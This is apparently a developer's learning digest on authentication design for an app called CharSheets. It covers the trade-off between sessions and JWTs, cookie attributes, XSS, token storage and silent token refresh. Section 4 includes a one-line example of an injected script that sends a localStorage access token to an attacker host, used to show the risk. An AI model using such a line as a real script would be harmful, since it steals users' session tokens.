---
tags: [charsheets, learnings, auth, security]
date: 2026-06-24
---

# Auth & Session Management — Learning Digest

> What I learned while designing CharSheets' authentication and session strategy. Captured 2026-06-24.

## 1. The fundamental trade-off: stateful vs. stateless

Every auth system sits on a spectrum:

```
Stateful ◄──────────────────────────────► Stateless
(sessions)                                (JWTs)
  │                                         │
  Revocable anytime                     No server state
  But: shared session store             But: can't revoke before expiry
```

There is no pure winner — only trade-offs you accept. The hybrid approach (short-lived JWT + httpOnly refresh token cookie) is a common pattern precisely because it grabs the best of both: stateless 99% of the time, revocable at the refresh boundary.

## 2. Cookie attributes are defense in depth

A single `Set-Cookie` header can carry multiple independent protections:

| Attribute | Defends against |
|-----------|----------------|
| `HttpOnly` | XSS token theft (JS can't read the cookie) |
| `Secure` | MITM sniffing on HTTP connections |
| `SameSite=Strict` | CSRF (cross-site requests don't send the cookie) |

Each covers a different attack vector. None alone is sufficient. Together they make the token a "ghost" — it travels with requests but can't be read, intercepted, or triggered cross-site.

Key insight I hadn't internalized before: `Secure` cookies **do** work on `http://localhost` in modern browsers. This is a deliberate spec exception to avoid forcing HTTPS in local dev. But it's still better to make it conditional (`env-dependent`) rather than rely on a browser quirk.

## 3. XSS still matters even with HttpOnly

`HttpOnly` prevents token *exfiltration*, but XSS still allows:

- Making API calls *as* the user (the cookie is attached automatically)
- Modifying the DOM (phishing, defacement)
- Keylogging

So `HttpOnly` is not a license to skip XSS prevention. It limits the blast radius — the attacker's access dies when the user closes the tab, rather than persisting until token expiry.

## 4. localStorage is the wrong place for tokens

This is widely repeated advice, but I now understand *why* concretely:

```js
// If an attacker injects ANY script:
fetch('https://evil.com/steal?t=' + localStorage.getItem('accessToken'))
// → token exfiltrated, attacker has long-lived access
```

In-memory storage (a JS variable) is better because:
- Lost on tab close → limits attack window
- Harder to exfiltrate from a generic XSS payload (attacker has to execute code in the page context, not just read a well-known key)

But it's still not immune — a sophisticated XSS can hook into the app's own API client. The real protection is preventing XSS in the first place (CSP headers, input sanitization, framework-level escaping).

## 5. Token refresh is a UX problem, not just a security one

The silent refresh pattern (intercept 401 → call `/refresh` → retry) seems simple but has an edge case: **concurrent 401s**.

If three API calls all return 401 simultaneously, the client must:
1. Detect the first 401
2. Start a refresh call
3. Queue the other two requests
4. On refresh success, retry all three with the new token
5. On refresh failure (refresh token also expired), redirect all three to sign-in

Without queuing, you get three parallel refresh calls → three new access tokens → two wasted round trips and potential race conditions on the server.

## 6. The refresh token doesn't need to be rotated (yet)

Some systems rotate the refresh token on every use (issue a new one, invalidate the old one). This adds defense against refresh token theft — if the attacker and the real user both try to refresh, one will fail, alerting to the theft.

For v1, we skip this. The refresh token is already httpOnly (unreachable by JS), the access token is short-lived (5-15 min), and the added complexity (token rotation + replay detection + clock skew handling) isn't worth it with zero users. We can add it later without changing the architecture — just the refresh endpoint.

## 7. Private beta deployment is simpler than I thought

Cloudflare Tunnel gives you production-grade HTTPS to a home machine with:
- No port forwarding
- No certificate management
- No exposed home IP
- A real domain name (just need a $10/year domain)

This means the `Secure` cookie attribute works in beta exactly as it will in production — no conditional logic needed if we always run through the tunnel.
